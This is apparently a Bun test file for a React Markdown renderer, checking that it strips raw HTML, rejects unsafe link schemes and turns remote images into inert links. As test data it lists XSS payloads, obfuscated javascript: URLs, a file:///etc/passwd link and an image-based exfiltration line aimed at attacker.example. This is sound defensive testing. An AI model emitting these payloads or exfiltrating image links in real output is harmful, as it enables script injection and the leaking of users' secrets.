import { describe, expect, test } from "bun:test";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { MarkdownContent } from "../components/MarkdownContent";
import {
  parseInlineMarkdown,
  parseMarkdownBlock,
  sanitizeLinkUrl,
  splitMarkdownBlocks,
  stripRawHtml,
} from "../lib/markdown";

function renderMd(markdown: string): string {
  return renderToStaticMarkup(createElement(MarkdownContent, { text: markdown }));
}

describe("Markdown code block copy bar", () => {
  test("renders language label and copy button with escaped code", () => {
    const html = renderMd('```ts\nconst a = "<script>";\n```');
    expect(html).toContain('data-testid="copy-code-button"');
    expect(html).toContain('aria-label="Copy code"');
    expect(html).toContain("ts</span>");
    expect(html).toContain("&lt;script&gt;");
    expect(html).not.toMatch(/<script\b/i);
  });
});

describe("Markdown XSS and exfiltration defenses", () => {
  test("strips raw HTML tags, scripts, styles, comments, and event-handler vectors", () => {
    const vectors = [
      '<script>alert("xss")</script>Hello',
      '<img src="https://evil.example/x" onerror="alert(1)">Safe',
      '<svg onload="alert(1)"><circle /></svg>After',
      '<iframe src="https://evil.example"></iframe>Text',
      "<style>body { background: url(https://evil.example/leak); }</style>Clean",
      "<!-- secret -->Visible",
      '<div onclick="alert(1)">Inside</div>',
      '<a href="javascript:alert(1)">Raw link</a>',
      "Tail <script src=https://evil.example/a.js",
    ];

    for (const vector of vectors) {
      const html = renderMd(vector);
      expect(html).not.toMatch(/<script\b/i);
      expect(html).not.toMatch(/<img\b/i);
      expect(html).not.toMatch(/<svg\b/i);
      expect(html).not.toMatch(/<iframe\b/i);
      expect(html).not.toMatch(/<style\b/i);
      expect(html).not.toMatch(/\bonerror=/i);
      expect(html).not.toMatch(/\bonload=/i);
      expect(html).not.toMatch(/\bonclick=/i);
      expect(html).not.toMatch(/javascript:/i);
    }

    expect(stripRawHtml("<script>alert(1)</script>Hello")).toBe("Hello");
    expect(stripRawHtml("a < b and c > d")).toBe("a < b and c > d");
  });

  test("strips unsafe URL schemes including obfuscated javascript:, data:, and vbscript:", () => {
    const unsafeUrls = [
      "javascript:alert(1)",
      "JAVASCRIPT:alert(1)",
      "  java\tscript:alert(1)",
      "java\nscript:alert(1)",
      "&#106;avascript:alert(1)",
      "&#x6a;avascript:alert(1)",
      "javascript&colon;alert(1)",
      "data:text/html,<script>alert(1)</script>",
      "data:image/svg+xml,<svg onload=alert(1)>",
      "vbscript:msgbox(1)",
      "file:///etc/passwd",
      "//evil.example/path",
      "/relative/path",
    ];

    for (const url of unsafeUrls) {
      expect(sanitizeLinkUrl(url)).toBeNull();
      const html = renderMd(`[Click me](${url})`);
      expect(html).not.toMatch(/<a\b/i);
      expect(html).not.toMatch(/href=/i);
      expect(html).toContain("Click me");
    }
  });

  test("renders remote Markdown images as inert links with zero <img> elements (anti-exfiltration)", () => {
    const exfilMarkdown = "Report: ![tracking pixel](https://attacker.example/leak?q=secret_token)";
    const html = renderMd(exfilMarkdown);

    expect(html).not.toMatch(/<img\b/i);
    expect(html).toContain('data-inert-image="true"');
    expect(html).toContain('href="https://attacker.example/leak?q=secret_token"');
    expect(html).toContain('rel="noopener noreferrer nofollow"');
    expect(html).toContain("attacker.example");
    expect(html).toContain("tracking pixel");

    // Unsafe image schemes produce neither <img> nor <a>.
    const unsafeImgHtml = renderMd("![bad](javascript:alert(1)) ![svg](data:image/svg+xml,<svg/>)");
    expect(unsafeImgHtml).not.toMatch(/<img\b/i);
    expect(unsafeImgHtml).not.toMatch(/<a\b/i);
    expect(unsafeImgHtml).toContain("[bad]");
    expect(unsafeImgHtml).toContain("[svg]");
  });

  test("linkifies only https:, http:, and mailto: and displays destination host", () => {
    const safeHttps = sanitizeLinkUrl("https://docs.example.test/guide?a=1");
    expect(safeHttps).toEqual({
      href: "https://docs.example.test/guide?a=1",
      host: "docs.example.test",
      protocol: "https:",
    });

    const safeMailto = sanitizeLinkUrl("mailto:pat@example.com");
    expect(safeMailto).toEqual({
      href: "mailto:pat@example.com",
      host: "pat@example.com",
      protocol: "mailto:",
    });

    const html = renderMd(
      "Read [the guide](https://docs.example.test/guide) or <mailto:pat@example.com>.",
    );
    expect(html).toContain('href="https://docs.example.test/guide"');
    expect(html).toContain('data-link-host="docs.example.test"');
    expect(html).toContain("(docs.example.test)");
    expect(html).toContain('href="mailto:pat@example.com"');
    expect(html).toContain('rel="noopener noreferrer nofollow"');
  });

  test("preserves escaped HTML literals inside inline code and fenced code blocks", () => {
    const md =
      "Use `<script>alert(1)</script>` safely.\n\n```html\n<img src=x onerror=alert(1)>\n```";
    const html = renderMd(md);
    expect(html).toContain("&lt;script&gt;alert(1)&lt;/script&gt;");
    expect(html).toContain("&lt;img src=x onerror=alert(1)&gt;");
    expect(html).not.toMatch(/<script\b/i);
    expect(html).not.toMatch(/<img\b/i);
  });

  test("splits Markdown into independent blocks including unclosed streaming fences", () => {
    const blocks = splitMarkdownBlocks(
      "# Heading\n\nParagraph one.\n\n- item 1\n- item 2\n\n```ts\nconst x = 1;",
    );
    expect(blocks).toHaveLength(4);
    expect(parseMarkdownBlock(blocks[0] ?? "").type).toBe("heading");
    expect(parseMarkdownBlock(blocks[1] ?? "").type).toBe("paragraph");
    expect(parseMarkdownBlock(blocks[2] ?? "").type).toBe("list");
    expect(parseMarkdownBlock(blocks[3] ?? "")).toEqual({
      type: "code",
      lang: "ts",
      code: "const x = 1;",
    });

    const inlines = parseInlineMarkdown("**bold** *em* ~~del~~ `code`");
    expect(inlines.map((n) => n.type)).toEqual([
      "strong",
      "text",
      "em",
      "text",
      "del",
      "text",
      "code",
    ]);
  });
});
